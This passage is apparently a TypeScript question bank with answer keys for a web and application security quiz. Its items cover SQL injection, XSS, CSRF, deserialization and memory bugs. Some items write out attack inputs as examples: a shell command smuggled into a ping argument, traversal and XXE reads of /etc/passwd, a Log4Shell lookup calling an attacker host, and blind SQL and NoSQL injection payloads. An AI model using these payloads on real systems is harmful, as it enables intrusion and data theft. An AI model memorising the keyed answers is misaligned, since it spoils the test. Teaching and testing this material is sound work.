import type { Difficulty, Question } from '../../../types';

const mk = (
  n: number,
  subtopic: string,
  difficulty: Difficulty,
  question: string,
  choices: [string, string, string, string],
  correctIndex: 0 | 1 | 2 | 3,
  explanation: string,
  calculationSteps?: string[]
): Question => ({
  id: `cyb-app-${String(n).padStart(3, '0')}`,
  event: 'cybersecurity',
  topic: 'Application & Web Security',
  subtopic,
  difficulty,
  question,
  choices,
  correctIndex,
  explanation,
  ...(calculationSteps ? { calculationSteps } : {}),
});

export const CYB_APP_WEB_SECURITY: Question[] = [
  // EASY (9)
  mk(1, 'SQL Injection', 'Easy',
    'What is the single most effective coding defense against SQL Injection (SQLi) vulnerabilities?',
    [
      'Using parameterized queries (prepared statements) that strictly separate SQL code from user-supplied data',
      'Hiding database table names inside HTML comments',
      'Encoding SQL queries in Base64 before concatenating strings',
      'Disabling HTTPS on the login form',
    ], 0,
    'Prepared statements bind user input as literal data parameters rather than executable SQL syntax, preventing attackers from altering query logic.'),

  mk(2, 'Cross-Site Scripting', 'Easy',
    'In a Cross-Site Scripting (XSS) attack, where does the attacker\'s malicious JavaScript actually execute?',
    [
      'Inside the victim\'s web browser in the context of the trusted website\'s origin',
      'Inside the database server\'s SQL engine',
      'Inside the perimeter router\'s routing table',
      'Inside the DNS authoritative root server',
    ], 0,
    'XSS injects attacker-controlled scripts into web pages viewed by other users, executing in the victim\'s browser with access to DOM content and non-HttpOnly cookies.'),

  mk(3, 'Cookie Security', 'Easy',
    'What does setting the `HttpOnly` flag on a session cookie protect against?',
    [
      'Client-side JavaScript (such as an XSS payload) reading the session cookie via `document.cookie`',
      'Man-in-the-middle interception over unencrypted HTTP',
      'SQL injection against the backend database',
      'Brute-force password guessing',
    ], 0,
    '`HttpOnly` prevents JavaScript from accessing the cookie (mitigating session theft via XSS), while the `Secure` flag ensures the cookie is sent only over HTTPS.'),

  mk(4, 'OWASP Top 10', 'Easy',
    'Which organization publishes the widely recognized "Top 10" list of the most critical web application security risks?',
    [
      'OWASP (Open Worldwide Application Security Project)',
      'ICANN',
      'IEEE',
      'IETF',
    ], 0,
    'OWASP maintains the OWASP Top 10, ASVS, and Cheat Sheet Series as open community standards for application security.'),

  mk(5, 'Input Validation', 'Easy',
    'Why is client-side JavaScript validation (such as `maxlength` or regex checks in the browser) NEVER sufficient for security on its own?',
    [
      'Attackers can easily bypass browser controls using proxies like Burp Suite or `curl` to send raw HTTP requests directly to the server',
      'JavaScript cannot validate email addresses',
      'Browsers disable JavaScript over HTTPS',
      'Client-side validation slows down database indexes',
    ], 0,
    'Client-side validation improves UX only; all security validation and authorization checks MUST be enforced server-side.'),

  mk(6, 'Error Handling', 'Easy',
    'Why should production web applications return generic error pages to users rather than full stack traces and raw SQL error messages?',
    [
      'Detailed error messages leak internal file paths, framework versions, and database schema details that aid attackers in crafting exploits',
      'Stack traces consume too much browser RAM',
      'Generic error pages automatically patch bugs in code',
      'HTTP forbids returning status code 500 with body text',
    ], 0,
    'Log full diagnostic details securely on the server, but display minimal generic error messages to external users to prevent information disclosure.'),

  mk(7, 'Broken Access Control', 'Easy',
    'A user logged in as customer `#1042` changes the URL from `/api/orders/1042` to `/api/orders/1043` and sees another customer\'s receipt. What vulnerability is this?',
    [
      'IDOR (Insecure Direct Object Reference) / Broken Object Level Authorization (BOLA)',
      'Buffer Overflow',
      'DNS Cache Poisoning',
      'Clickjacking',
    ], 0,
    'IDOR/BOLA occurs when an endpoint trusts a user-supplied object ID without verifying that the authenticated caller is authorized to access that specific record.'),

  mk(8, 'Directory Traversal', 'Easy',
    'An attacker requests `https://example.com/download?file=../../../../etc/passwd` to read sensitive server files outside the web root. What vulnerability is this?',
    [
      'Path Traversal (Directory Traversal)',
      'Cross-Site Request Forgery',
      'Clickjacking',
      'ARP Spoofing',
    ], 0,
    'Path traversal abuses `../` sequences to escape the intended directory; canonicalizing paths and checking against an allowlist or safe base directory prevents it.'),

  mk(9, 'Secure Coding', 'Easy',
    'Why should developers NEVER hardcode API keys, database passwords, or JWT signing secrets directly inside source code committed to Git?',
    [
      'Anyone with repo access (or if the repo/logs leak) gains permanent access to those credentials, even after deleting them in a later commit because Git retains history',
      'Git cannot store strings longer than 32 characters',
      'Hardcoded keys automatically expire after 24 hours',
      'Compilers strip all string literals containing numbers',
    ], 0,
    'Secrets belong in environment variables or a dedicated secrets manager (Vault, AWS Secrets Manager) — never in version control.'),

  // MEDIUM (15)
  mk(10, 'XSS Types', 'Medium',
    'What is the difference between Stored (Persistent) XSS and Reflected XSS?',
    [
      'Stored XSS saves the malicious payload in the server\'s database (affecting every visitor who loads the page), whereas Reflected XSS bounces the payload off a crafted URL/request back to a single victim',
      'Reflected XSS runs on the server, whereas Stored XSS runs in the router',
      'Stored XSS only works on HTTP, whereas Reflected XSS only works on HTTPS',
      'Reflected XSS requires admin privileges to exploit',
    ], 0,
    'Stored XSS (e.g., in a comment or profile bio) is higher impact because victims are exploited automatically simply by viewing the infected page.'),

  mk(11, 'CSRF', 'Medium',
    'How does Cross-Site Request Forgery (CSRF) exploit a victim\'s authenticated web session, and what two defenses prevent it?',
    [
      'A malicious site tricks the victim\'s browser into sending an unintended state-changing request with auto-attached session cookies; prevented by anti-CSRF tokens and `SameSite=Lax/Strict` cookies',
      'An attacker steals the database password; prevented by Base64 encoding',
      'An attacker injects JavaScript into the target DOM; prevented by SQL prepared statements',
      'An attacker intercepts Wi-Fi packets; prevented by HSTS',
    ], 0,
    'Because browsers attach cookies automatically on cross-site requests, unpredictable per-session anti-CSRF tokens and `SameSite` cookie attributes ensure requests originate from the legitimate site.'),

  mk(12, 'Content Security Policy', 'Medium',
    'How does a strict Content Security Policy (CSP) HTTP response header reduce the impact of XSS?',
    [
      'By restricting which script origins can execute and blocking inline `<script>` tags unless they carry a valid per-request cryptographic nonce or hash',
      'By encrypting all HTML pages with AES-256',
      'By forcing all database queries to use prepared statements',
      'By hiding the server\'s IP address from DNS lookups',
    ], 0,
    'CSP acts as defense-in-depth: even if an attacker injects `<script>alert(1)</script>`, the browser refuses to execute unauthorized inline or third-party scripts.'),

  mk(13, 'Clickjacking', 'Medium',
    'An attacker overlays a transparent `<iframe>` of a banking transfer page on top of a fake "Claim Prize" button. Which HTTP response header defends against this Clickjacking attack?',
    [
      '`Content-Security-Policy: frame-ancestors \'none\'` (and legacy `X-Frame-Options: DENY`)',
      '`Access-Control-Allow-Origin: *`',
      '`Cache-Control: public`',
      '`X-Powered-By: Express`',
    ], 0,
    '`frame-ancestors \'none\'` instructs browsers to refuse embedding the page inside any third-party iframe, defeating UI redressing/clickjacking.'),

  mk(14, 'SSRF', 'Medium',
    'A web app includes a "Fetch preview from URL" feature where the server fetches whatever URL the user provides. An attacker enters `http://127.0.0.1:8080/admin` or a cloud metadata IP. What vulnerability is this?',
    [
      'Server-Side Request Forgery (SSRF)',
      'Cross-Site Scripting (XSS)',
      'Clickjacking',
      'Session Fixation',
    ], 0,
    'SSRF tricks the backend server into making HTTP requests to internal loopback, LAN, or cloud metadata endpoints unreachable from the outside internet.'),

  mk(15, 'SAST vs DAST', 'Medium',
    'What is the difference between SAST (Static Application Security Testing) and DAST (Dynamic Application Security Testing) in a DevSecOps pipeline?',
    [
      'SAST analyzes source code/bytecode before execution (white-box), whereas DAST tests the running application from the outside by sending crafted inputs (black-box)',
      'SAST tests network cables, whereas DAST tests firewalls',
      'SAST only finds runtime memory leaks, whereas DAST only checks spelling',
      'DAST requires full access to uncompiled source code',
    ], 0,
    'SAST catches coding flaws early in PRs/IDEs with exact line numbers, while DAST detects runtime, configuration, and authentication issues in deployed staging environments.'),

  mk(16, 'Software Composition Analysis', 'Medium',
    'What is the primary purpose of Software Composition Analysis (SCA) and generating an SBOM (Software Bill of Materials)?',
    [
      'Inventorying all third-party open-source dependencies (direct and transitive) and flagging known CVEs (like Log4Shell) and license risks',
      'Encrypting compiled binaries with RSA-2048',
      'Measuring website page load speed',
      'Replacing unit tests with penetration tests',
    ], 0,
    'Modern apps are 70–90% third-party libraries; SCA + SBOMs let teams instantly know whether a newly disclosed CVE affects any service in production.'),

  mk(17, 'Command Injection', 'Medium',
    'A web tool runs `ping -c 1 ` + userInput via a system shell. An attacker submits `8.8.8.8; cat /etc/shadow`. What vulnerability is this and how should it be fixed?',
    [
      'OS Command Injection; avoid invoking a shell (use parameterized exec APIs like `execFile` with an argument array) and strictly allowlist valid IP format',
      'SQL Injection; add HTML escaping',
      'XSS; set HttpOnly on cookies',
      'CSRF; add a SameSite cookie flag',
    ], 0,
    'Concatenating untrusted input into a shell string allows metacharacters (`;`, `|`, `&&`, `` ` ``) to execute arbitrary OS commands.'),

  mk(18, 'Memory Safety', 'Medium',
    'In C/C++, what occurs during a stack-based buffer overflow?',
    [
      'Writing more bytes into a fixed-size local buffer than allocated overwrites adjacent stack data—including the saved return address—allowing control-flow hijacking',
      'The hard drive runs out of disk space',
      'The browser clears all session cookies',
      'The database locks a table during a transaction',
    ], 0,
    'Overwriting the saved instruction pointer (RIP/EIP) on the stack lets attackers redirect execution to shellcode or ROP gadgets unless bounded functions and mitigations are used.'),

  mk(19, 'Session Management', 'Medium',
    'How does a "Session Fixation" attack work, and what single backend step prevents it?',
    [
      'The attacker forces a known session ID onto the victim before login and reuses it once the victim authenticates; prevented by regenerating a brand-new session ID immediately upon login',
      'The attacker guesses the user\'s birthday; prevented by CAPTCHA',
      'The attacker steals the server\'s TLS key; prevented by HSTS',
      'The attacker modifies client-side CSS; prevented by CSP',
    ], 0,
    'Always invalidate the pre-authentication session identifier and issue a fresh CSPRNG-generated session ID after successful login or privilege elevation.'),

  mk(20, 'File Upload Security', 'Medium',
    'An attacker uploads a malicious PHP script renamed to `avatar.php.jpg` or with a spoofed `Content-Type: image/jpeg` header. Which defense best secures file uploads?',
    [
      'Validate actual file magic bytes/re-encode the image, rename to a random UUID without user-controlled extensions, and store outside the executable web root (e.g., S3 with `Content-Disposition: attachment`)',
      'Only check that the filename ends with `.jpg` in JavaScript',
      'Trust the browser\'s `Content-Type` header',
      'Store uploaded files inside `/var/www/html/cgi-bin/`',
    ], 0,
    'Attackers trivially spoof extensions and MIME headers; server-side content verification, random filenames, and non-executable object storage stop web-shell uploads.'),

  mk(21, 'CORS Misconfiguration', 'Medium',
    'Why is returning BOTH `Access-Control-Allow-Origin: <reflected Origin header>` AND `Access-Control-Allow-Credentials: true` on an authenticated API a severe vulnerability?',
    [
      'Any malicious website can make credentialed cross-origin `fetch()` requests from a logged-in victim\'s browser and read private API responses, bypassing the Same-Origin Policy',
      'It disables HTTPS encryption on the API',
      'It causes SQL queries to run twice',
      'It blocks legitimate mobile apps from connecting',
    ], 0,
    'Blindly reflecting arbitrary `Origin` headers with `Allow-Credentials: true` allows any external site to steal authenticated user data; strictly validate `Origin` against an exact allowlist.'),

  mk(22, 'Open Redirect', 'Medium',
    'Why is an unvalidated Open Redirect (`https://trustedbank.com/login?next=https://evil-phish.com`) dangerous even though it does not directly execute JavaScript?',
    [
      'Attackers abuse the trusted domain\'s reputation in phishing links to redirect victims seamlessly to credential-harvesting sites or steal OAuth authorization codes',
      'It immediately grants root shell access on the web server',
      'It corrupts the browser\'s TLS root store',
      'It deletes rows from the SQL database',
    ], 0,
    'Validate redirect destinations against relative paths or an explicit server-side allowlist of trusted URLs.'),

  mk(23, 'Security Headers', 'Medium',
    'What does the HTTP header `X-Content-Type-Options: nosniff` prevent?',
    [
      'Browsers MIME-sniffing an uploaded text/image file and executing it as JavaScript or HTML',
      'Attackers sniffing Wi-Fi packets on a public network',
      'Search engines indexing private pages',
      'Users saving screenshots of the webpage',
    ], 0,
    'Without `nosniff`, browsers may ignore a declared `text/plain` MIME type and execute embedded script content if the bytes look like HTML/JS.'),

  mk(24, 'CVSS Scoring', 'Medium',
    'In CVSS v3.1 / v4.0, a vulnerability has a Base Score of 9.8. Which severity tier does this represent, and what does a high score typically indicate?',
    [
      'Critical (9.0–10.0) — typically remotely exploitable over the network with low complexity, no authentication, no user interaction, and high CIA impact',
      'Low (0.1–3.9) — requires physical access and admin privileges',
      'Medium (4.0–6.9) — minor cosmetic UI issue',
      'Informational (0.0) — best-practice suggestion only',
    ], 0,
    'CVSS ranges: None (0.0), Low (0.1–3.9), Medium (4.0–6.9), High (7.0–8.9), Critical (9.0–10.0).'),

  // HARD (21)
  mk(25, 'JWT Vulnerabilities', 'Hard',
    'How does the classic JWT "Algorithm Confusion" (`RS256` → `HS256`) attack allow an attacker to forge an arbitrary admin JWT?',
    [
      'The attacker changes the header `alg` from `RS256` to `HS256` and signs the forged token using the server\'s PUBLIC RSA key as the HMAC symmetric secret—which a naive verifier accepts',
      'The attacker Base64-decodes the token and deletes the header',
      'The attacker cracks the 2048-bit RSA private key in 5 seconds',
      'The attacker replays an expired cookie over HTTP',
    ], 0,
    'Servers must NEVER trust the `alg` field from an untrusted JWT header to select the verification key; explicitly pin the allowed algorithm(s) server-side and reject `"none"`.'),

  mk(26, 'Insecure Deserialization', 'Hard',
    'Why is deserializing untrusted binary data (e.g., Java `ObjectInputStream`, Python `pickle`, PHP `unserialize()`) often an instant Remote Code Execution (RCE) vulnerability?',
    [
      'Deserialization reconstructs arbitrary object graphs and invokes magic lifecycle methods (`readObject`, `__reduce__`, `__wakeup`), letting attackers chain existing classpath "gadget chains" into OS command execution',
      'Binary formats cannot be sent over HTTPS',
      'Deserialization disables the server\'s firewall',
      'JSON parsers automatically execute shell scripts',
    ], 0,
    'Never deserialize untrusted native objects; use safe data-only formats like JSON with strict schema validation.'),

  mk(27, 'XXE Injection', 'Hard',
    'An enterprise invoice portal parses uploaded XML files using a default legacy XML parser. An attacker uploads an XML file declaring `<!ENTITY xxe SYSTEM "file:///etc/passwd">`. What is this attack and the exact fix?',
    [
      'XML External Entity (XXE) injection; fix by disabling DTDs and external entity resolution in the XML parser configuration',
      'XSS; fix by adding HttpOnly cookies',
      'SQLi; fix by escaping single quotes',
      'CSRF; fix by adding SameSite=Strict',
    ], 0,
    'XXE allows local file disclosure, SSRF, and Billion Laughs DoS; disabling `disallow-doctype-decl` / external entities eliminates it.'),

  mk(28, 'Blind SQL Injection', 'Hard',
    'A login endpoint never displays database errors or query output, yet an attacker still extracts the entire `users` table by injecting `AND IF(SUBSTRING(password,1,1)=\'a\', SLEEP(5), 0)`. What technique is this?',
    [
      'Time-Based Blind SQL Injection',
      'Error-Based SQL Injection',
      'DOM-Based XSS',
      'HTTP Request Smuggling',
    ], 0,
    'When responses show neither data nor boolean differences, attackers use conditional database delays (`SLEEP`/`WAITFOR DELAY`/`pg_sleep`) to infer data bit-by-bit.'),

  mk(29, 'SSTI', 'Hard',
    'A web app renders a user\'s `name` parameter directly inside a Jinja2 template string: `render_template_string("Hello " + name)`. An attacker enters `{{ 7*7 }}` and sees `Hello 49`. What vulnerability has been confirmed?',
    [
      'Server-Side Template Injection (SSTI), which typically escalates directly to server-side Remote Code Execution (RCE)',
      'Reflected Cross-Site Scripting (XSS)',
      'Client-Side Prototype Pollution',
      'Clickjacking',
    ], 0,
    'Passing untrusted input into the template *definition* rather than as a template *data variable* lets attackers evaluate arbitrary server-side expressions and execute OS commands.'),

  mk(30, 'Memory Protections', 'Hard',
    'How do DEP/NX (Data Execution Prevention) and ASLR (Address Space Layout Randomization) work together to defeat classic buffer overflow exploits?',
    [
      'DEP/NX marks stack and heap memory non-executable (blocking injected shellcode), while ASLR randomizes library/stack base addresses each run (blocking hardcoded jump/ROP addresses)',
      'DEP encrypts the hard drive, while ASLR rotates user passwords',
      'DEP blocks SQL injection, while ASLR blocks XSS',
      'DEP disables TCP ports, while ASLR randomizes MAC addresses',
    ], 0,
    'Together with Stack Canaries (detecting stack overwrite before `ret`) and CFI, DEP + ASLR raise the bar significantly against memory corruption exploits.'),

  mk(31, 'Race Conditions / TOCTOU', 'Hard',
    'A coupon-redemption endpoint checks `SELECT used FROM coupons WHERE code=?`, applies a $50 credit if `used=false`, and then runs `UPDATE coupons SET used=true`. An attacker sends 20 concurrent requests in the same millisecond and gets $1,000 in credit. What flaw is this and how is it fixed?',
    [
      'TOCTOU (Time-of-Check to Time-of-Use) race condition; fix with atomic database transactions (`UPDATE ... WHERE used=false` checking affected rows, or row-level `SELECT ... FOR UPDATE` locks)',
      'SQL Injection; fix with WAF rules',
      'Buffer Overflow; fix with ASLR',
      'IDOR; fix with UUIDs',
    ], 0,
    'Non-atomic check-then-act logic lets parallel requests pass the check before the state updates; atomic conditional updates or database locks serialize access safely.'),

  mk(32, 'OAuth 2.0 & PKCE', 'Hard',
    'Why is PKCE (Proof Key for Code Exchange, RFC 7636) mandatory for OAuth 2.0 Authorization Code flows in mobile apps and Single Page Applications (SPAs)?',
    [
      'Public clients cannot keep a static `client_secret` safe; PKCE binds each authorization code to a per-request random `code_verifier` and SHA-256 `code_challenge`, preventing authorization code interception',
      'PKCE encrypts the user\'s password in Base64',
      'PKCE replaces HTTPS with HTTP',
      'PKCE eliminates the need for access token expiration',
    ], 0,
    'Even if a malicious app intercepts the OAuth redirect authorization code, it cannot exchange it for tokens without possessing the original `code_verifier`.'),

  mk(33, 'Mass Assignment', 'Hard',
    'A Node/Express registration handler passes `req.body` directly into `User.create(req.body)`. An attacker includes `"role": "admin"` in the JSON payload and gains administrator privileges. What vulnerability is this?',
    [
      'Mass Assignment (Broken Object Property Level Authorization)',
      'Cross-Site Request Forgery',
      'Server-Side Request Forgery',
      'XML External Entity Injection',
    ], 0,
    'Always explicitly allowlist permitted input fields (e.g., `{ username, email, password }`) rather than binding raw request payloads directly to ORM models.'),

  mk(34, 'DOM-Based XSS', 'Hard',
    'Why can a DOM-Based XSS vulnerability (`element.innerHTML = location.hash.slice(1)`) completely evade a network Web Application Firewall (WAF)?',
    [
      'URL fragments after `#` are never sent to the web server in HTTP requests—the malicious payload stays purely client-side inside the browser',
      'WAFs cannot inspect JavaScript files',
      'DOM XSS only executes over UDP',
      'Browsers encrypt the URL fragment before sending it to the WAF',
    ], 0,
    'Because `#fragment` never crosses the wire, server-side WAFs never see it; defense requires safe DOM sinks (`textContent` instead of `innerHTML`) and Trusted Types / DOMPurify.'),

  mk(35, 'GraphQL Security', 'Hard',
    'Which security risks are uniquely prominent in GraphQL APIs compared to traditional REST endpoints?',
    [
      'Deeply nested/circular query DoS, batching brute-force attacks, exposed schema introspection in production, and per-field authorization gaps',
      'ARP spoofing and VLAN hopping',
      'BIOS rootkit persistence',
      'DNS cache poisoning',
    ], 0,
    'Securing GraphQL requires disabling production introspection, enforcing query depth and complexity limits, rate-limiting batched aliases, and checking authorization inside every resolver.'),

  mk(36, 'Subresource Integrity', 'Hard',
    'A web app loads a JavaScript library from a third-party CDN. How does Subresource Integrity (SRI) protect users if that CDN is later compromised?',
    [
      'The `<script integrity="sha384-...">` attribute forces the browser to verify the downloaded file\'s cryptographic hash and refuse execution if a single byte was tampered with',
      'SRI encrypts the JavaScript file with the user\'s password',
      'SRI blocks all third-party cookies',
      'SRI caches the script inside the DNS resolver',
    ], 0,
    'SRI guarantees that third-party CDN assets have not been silently trojanized (defending against Magecart-style supply-chain skimmers).'),

  mk(37, 'SQLi Defense Nuance', 'Hard',
    'A developer uses parameterized queries for values, but builds dynamic sorting with `ORDER BY ${req.query.sortCol}`. Why is this STILL vulnerable to SQL injection, and how do you fix it?',
    [
      'SQL parameters cannot bind identifiers (column/table names or ASC/DESC keywords); fix by validating `sortCol` against a strict hardcoded allowlist map',
      'ORDER BY clauses cannot be exploited in SQL',
      'Prepared statements automatically sanitize template literals',
      'Adding `LIMIT 10` prevents all SQL injection',
    ], 0,
    'Because SQL engines only parameterize literal values, any dynamic column name, table name, or sort direction must be mapped through a strict allowlist.'),

  mk(38, 'API Rate Limiting & BFLA', 'Hard',
    'What is the difference between BOLA (Broken Object Level Authorization) and BFLA (Broken Function Level Authorization) in the OWASP API Security Top 10?',
    [
      'BOLA lets a user access another user\'s object (horizontal), whereas BFLA lets a regular user invoke a privileged/admin API function (vertical, e.g., `DELETE /api/admin/users`)',
      'BOLA affects REST only, whereas BFLA affects SOAP only',
      'BFLA is a network firewall misconfiguration',
      'They are both types of Cross-Site Scripting',
    ], 0,
    'BOLA fails object-ownership checks (horizontal privilege escalation); BFLA fails role/capability checks on administrative or privileged endpoints (vertical privilege escalation).'),

  mk(39, 'Regex DoS (ReDoS)', 'Hard',
    'How can a single 50-character HTTP input string freeze a Node.js web server\'s CPU at 100% via a ReDoS (Regular Expression Denial of Service) vulnerability?',
    [
      'Catastrophic backtracking in a backtracking regex engine (e.g., `(a+)+$` on `"aaaaaaaaaaaaaaaaaaaaaaaaX"`) causes exponential O(2^n) runtime, blocking the single-threaded event loop',
      'Regular expressions execute OS shell commands automatically',
      'Regex engines allocate 1 GB of RAM per character',
      'Node.js crashes whenever a string contains uppercase letters',
    ], 0,
    'Avoid nested quantifiers and ambiguous alternations, enforce input length limits, or use linear-time regex engines (like RE2).'),

  mk(40, 'Fuzzing', 'Hard',
    'How does coverage-guided fuzzing (such as AFL++ or libFuzzer) uncover deep memory-corruption bugs faster than manual code review alone?',
    [
      'It automatically mutates inputs and uses runtime code-coverage instrumentation to steer mutations toward unexplored execution branches until a crash or sanitizer violation occurs',
      'It guesses user passwords using a dictionary',
      'It statically scans comments for TODO markers',
      'It replaces the compiler with an interpreter',
    ], 0,
    'Pairing coverage-guided fuzzers with AddressSanitizer (ASan) and UndefinedBehaviorSanitizer (UBSan) systematically exposes buffer overflows, use-after-free, and integer overflows.'),

  mk(41, 'Integer Overflow', 'Hard',
    'In C, an e-commerce server calculates total buffer size as `uint16_t size = count * 1024;` where `count = 64`. What happens in 16-bit unsigned arithmetic and what security bug results?',
    [
      '64 × 1024 = 65,536 wraps around modulo 2^16 to `size = 0`, allocating a tiny/zero buffer followed by a massive heap buffer overflow when copying 64 items',
      'The CPU automatically upgrades `uint16_t` to 128-bit precision',
      'The multiplication equals 65,535 safely',
      'The compiler blocks all multiplications by 1024',
    ], 0,
    'Unsigned 16-bit integers hold 0..65,535; 65,536 wraps to 0. Checking for overflow before arithmetic prevents heap corruption.',
    ['Max uint16_t = 2^16 − 1 = 65,535', '64 × 1,024 = 65,536', '65,536 mod 65,536 = 0 → undersized allocation + heap overflow']),

  mk(42, 'Second-Order SQLi', 'Hard',
    'How does a Second-Order SQL Injection differ from a standard First-Order SQL Injection?',
    [
      'The malicious payload is safely stored in the database on the first request (using prepared statements), but triggers later when another backend job or page retrieves that stored value and concatenates it unsafely into a new SQL query',
      'It requires two attackers typing simultaneously',
      'It only affects NoSQL databases',
      'It executes only on backup servers',
    ], 0,
    'Even data coming FROM your own database must be treated as untrusted and parameterized in every subsequent query.'),

  mk(43, 'Secure SDLC', 'Hard',
    'What does "Shift Left" mean in modern DevSecOps and Secure SDLC?',
    [
      'Integrating threat modeling, SAST, SCA, secret scanning, and security unit tests early in design and CI/CD rather than waiting for a late pre-release penetration test',
      'Moving all production servers to Western data centers',
      'Replacing backend developers with network engineers',
      'Deleting legacy logs older than 7 days',
    ], 0,
    'Catching design and coding flaws during design/PR review is dramatically cheaper and faster to remediate than discovering them in production.'),

  mk(44, 'NoSQL Injection', 'Hard',
    'A MongoDB login route executes `db.users.findOne({ username: req.body.username, password: req.body.password })`. An attacker sends JSON `{"username": "admin", "password": {"$ne": ""}}`. What happens?',
    [
      'NoSQL Injection: MongoDB interprets `{"$ne": ""}` as a query operator ("password not equal to empty string") and logs the attacker in as `admin` without knowing the password',
      'MongoDB throws a syntax error because JSON cannot contain `$`',
      'The password is automatically hashed with Argon2id',
      'Nothing, because MongoDB is immune to injection',
    ], 0,
    'Validating that input fields are primitive strings (and stripping `$`/`.` operator keys) plus comparing password hashes in application code prevents NoSQL operator injection.'),

  mk(45, 'Format String Bug', 'Hard',
    'In C, why is calling `printf(user_input);` instead of `printf("%s", user_input);` a critical security vulnerability?',
    [
      'An attacker supplying format specifiers like `%x` and `%n` can leak arbitrary stack memory (defeating ASLR) and write values to arbitrary memory addresses',
      'It prints text in lowercase instead of uppercase',
      'It slows down console output by 5%',
      'It only affects Windows Notepad',
    ], 0,
    'The `%n` specifier writes the number of bytes printed so far to a pointer popped off the stack—turning a logging mistake into arbitrary memory write/RCE.'),

  // VERY HARD (15)
  mk(46, 'HTTP Request Smuggling', 'Very Hard',
    'In a CL.TE HTTP/1.1 Request Smuggling attack, how does an attacker poison the back-end request queue to hijack another user\'s request?',
    [
      'The front-end proxy parses `Content-Length` while the back-end server parses `Transfer-Encoding: chunked`, causing a crafted second request in the body to be buffered on the back-end and prepended to the next victim\'s request',
      'The attacker encrypts the HTTP header with AES-ECB',
      'The attacker downgrades TLS 1.3 to SSLv2',
      'The attacker floods the proxy with ICMP packets',
    ], 0,
    'Ambiguity between `Content-Length` and `Transfer-Encoding` desynchronizes front-end/back-end request boundaries; using end-to-end HTTP/2 (without HTTP/1.1 downgrade) and rejecting ambiguous headers prevents it.'),

  mk(47, 'Web Cache Poisoning', 'Very Hard',
    'How does an attacker weaponize an "unkeyed HTTP header" (such as `X-Forwarded-Host`) to achieve Web Cache Poisoning?',
    [
      'The CDN cache ignores `X-Forwarded-Host` in its cache key, but the backend reflects it into a `<script src="...">` URL—causing the poisoned malicious response to be cached and served to EVERY subsequent visitor',
      'The attacker modifies the CDN\'s physical RAM chips',
      'The attacker clears the victim\'s browser history',
      'The attacker changes the server\'s DNS TTL to 0',
    ], 0,
    'When unkeyed inputs influence cached responses, a single crafted request delivers Stored-XSS-level impact to all users without needing a database write.'),

  mk(48, 'Prototype Pollution', 'Very Hard',
    'In a JavaScript/Node.js application using an unsafe recursive `merge(target, userJson)` function, an attacker sends `{"__proto__": {"isAdmin": true}}`. What happens?',
    [
      'Prototype Pollution modifies `Object.prototype.isAdmin = true` globally across the process, causing any object lacking an explicit `isAdmin` property to inherit `true` (potentially bypassing auth or achieving RCE via template gadgets)',
      'Node.js automatically restarts in safe mode',
      'Only the attacker\'s local browser variable changes',
      'JSON.parse rejects all keys starting with underscores',
    ], 0,
    'Mitigate by rejecting `__proto__`, `constructor`, and `prototype` keys during merges, using `Object.create(null)` maps, or freezing `Object.prototype`.'),

  mk(49, 'ROP (Return-Oriented Programming)', 'Very Hard',
    'How does Return-Oriented Programming (ROP) bypass Data Execution Prevention (DEP/NX) during a memory-corruption exploit?',
    [
      'Instead of injecting new shellcode onto a non-executable stack, the attacker chains together short existing executable instruction sequences ending in `ret` ("gadgets") already present in memory',
      'ROP disables the CPU\'s MMU hardware',
      'ROP recompiles the program with JavaScript',
      'ROP encrypts the stack with AES-GCM',
    ], 0,
    'Because ROP reuses legitimate executable code pages (`.text`/libc), NX alone cannot stop it; ASLR, Control-Flow Integrity (CFI / Intel CET), and Pointer Authentication (PAC) defend against ROP.'),

  mk(50, 'Use-After-Free (UAF)', 'Very Hard',
    'How does an attacker turn a C++ Use-After-Free (UAF) heap vulnerability into arbitrary code execution?',
    [
      'After an object is freed while a dangling pointer remains, the attacker sprays attacker-controlled data into the same freed heap slot (forging a fake vtable pointer) so the next virtual method call jumps to attacker-controlled code',
      'By filling the CPU registers with zeros',
      'By deleting the `.cpp` source file from disk',
      'By sending an oversized DNS query',
    ], 0,
    'Dangling pointers dereferencing reclaimed heap memory enable vtable hijacking; memory-safe languages (Rust, Go, managed runtimes) or smart pointers + hardened allocators eliminate UAF.'),

  mk(51, 'OAuth Redirect & Token Theft', 'Very Hard',
    'In an OAuth 2.0 Authorization Code flow, why must the authorization server validate `redirect_uri` using EXACT string matching rather than substring or prefix matching?',
    [
      'Loose matching lets an attacker point `redirect_uri` to an open redirect or attacker-controlled path on an allowed domain, leaking the victim\'s authorization code via the `Referer` header or redirect chain',
      'Substring matching slows down TLS handshakes',
      'Exact matching encrypts the OAuth access token',
      'Browsers reject URLs containing query strings',
    ], 0,
    'OAuth 2.0 Security Best Current Practice (RFC 9700) mandates exact `redirect_uri` comparison, PKCE, and avoiding the deprecated Implicit grant.'),

  mk(52, 'XS-Leaks', 'Very Hard',
    'What are Cross-Site Leaks (XS-Leaks), and how do `Cross-Origin-Opener-Policy (COOP)` and `Fetch Metadata` headers help mitigate them?',
    [
      'XS-Leaks infer private cross-origin state (e.g., whether a user is logged in or has a search hit) via browser side channels like timing, error events, or frame counts; COOP isolates browsing contexts and Fetch Metadata lets servers block unexpected cross-site requests',
      'XS-Leaks dump the SQL database directly via `SELECT *`',
      'XS-Leaks decrypt TLS 1.3 traffic over Wi-Fi',
      'COOP disables all JavaScript execution globally',
    ], 0,
    'Even without XSS, cross-site side channels leak sensitive user state; defense-in-depth combines `SameSite` cookies, COOP/CORP/COEP, and `Sec-Fetch-Site` validation.'),

  mk(53, 'Deserialization & JNDI (Log4Shell)', 'Very Hard',
    'What was the root mechanism behind Log4Shell (CVE-2021-44228) that turned a single HTTP `User-Agent` header into unauthenticated RCE?',
    [
      'Log4j2 evaluated `${jndi:ldap://attacker/Exploit}` lookup expressions inside logged strings, causing the server to contact the attacker\'s LDAP server and load/execute a remote malicious Java class',
      'Log4j2 suffered a stack buffer overflow in C++',
      'Log4j2 stored admin passwords in plaintext cookies',
      'Log4j2 failed to verify TLS certificates on port 443',
    ], 0,
    'Log4Shell combined untrusted input reaching a string-interpolation lookup engine with unsafe JNDI remote class loading—demonstrating why SCA/SBOMs and egress filtering are essential.'),

  mk(54, 'Web Cache Deception', 'Very Hard',
    'How does Web Cache Deception differ from Web Cache Poisoning?',
    [
      'Cache Deception tricks an authenticated victim into visiting a crafted URL like `/account/profile/nonexistent.css` so the CDN mistakenly caches the victim\'s PRIVATE page as a static asset for the attacker to download later',
      'Cache Deception injects malware into the server\'s SQL database',
      'Cache Deception only affects DNS resolvers',
      'They are identical names for ARP poisoning',
    ], 0,
